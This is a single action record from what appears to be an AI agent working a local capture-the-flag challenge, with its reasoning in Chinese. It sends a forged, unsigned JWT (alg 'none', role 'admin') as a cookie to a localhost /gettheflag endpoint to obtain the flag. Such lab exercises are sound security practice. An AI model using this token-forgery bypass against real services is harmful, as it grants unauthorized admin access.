# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 直接用admin cookie访问/gettheflag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 预期200且响应体含flag字符串","directly_call_identifier":"admin_token_gettheflag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/gettheflag"},"human_readable_thought":"直接用admin cookie访问/gettheflag","next_movements":[{"content":"使用admin token访问/gettheflag获取flag","id":"access_gettheflag","op":"add"}]}
```

